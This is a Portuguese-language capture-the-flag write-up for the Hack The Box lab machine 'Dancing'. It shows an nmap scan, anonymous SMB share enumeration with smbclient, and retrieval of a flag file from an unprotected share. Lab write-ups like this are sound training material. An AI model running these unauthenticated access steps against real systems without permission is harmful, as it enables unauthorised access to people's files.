# Dancing - Hack The Box

* **Plataforma:** Hack The Box (Starting Point - Tier 0)
* **Sistema Operacional:** Windows
* **Dificuldade:** Muito Fácil

---

## 1. Reconhecimento e Conectividade

Após estabelecer a conexão com a rede do laboratório via OpenVPN e iniciar a instância alvo, foi realizada uma varredura de portas e detecção de serviços com o Nmap:

```bash
nmap -sV <IP_DO_ALVO>
```

**Resultados relevantes:**
* `135/tcp open msrpc`: Microsoft Windows RPC.
* `139/tcp open netbios-ssn`: Serviço de sessão NetBIOS sobre TCP/IP.
* `445/tcp open microsoft-ds`: Protocolo SMB (Server Message Block) direto sobre TCP, utilizado para compartilhamento de arquivos em rede no Windows.
* `5985/tcp open http`: Microsoft HTTPAPI httpd 2.0 (WinRM).

---

## 2. Enumeração e Exploração (Acesso Inicial)

Com o serviço SMB exposto na porta 445, foi utilizada a ferramenta `smbclient` para listar os compartilhamentos (*shares*) disponíveis sem autenticação (`-N`):

```bash
smbclient -L <IP_DO_ALVO> -N
```

Entre os compartilhamentos administrativos padrão (`ADMIN$`, `C$`, `IPC$`), foi identificado um compartilhamento público chamado **`WorkShares`**. A conexão foi estabelecida sem necessidade de senha:

```bash
smbclient //<IP_DO_ALVO>/WorkShares -N
```

---

## 3. Pós-Exploração e Captura da Flag

Dentro do shell interativo do SMB (`smb: \>`), os diretórios foram listados e a pasta do usuário `James.P` foi acessada para transferir a flag para a máquina local:

```bash
ls
cd James.P
ls
get flag.txt
exit
```

De volta ao terminal do Kali Linux, o conteúdo do arquivo foi lido para obter o sinalizador:

```bash
cat flag.txt
```
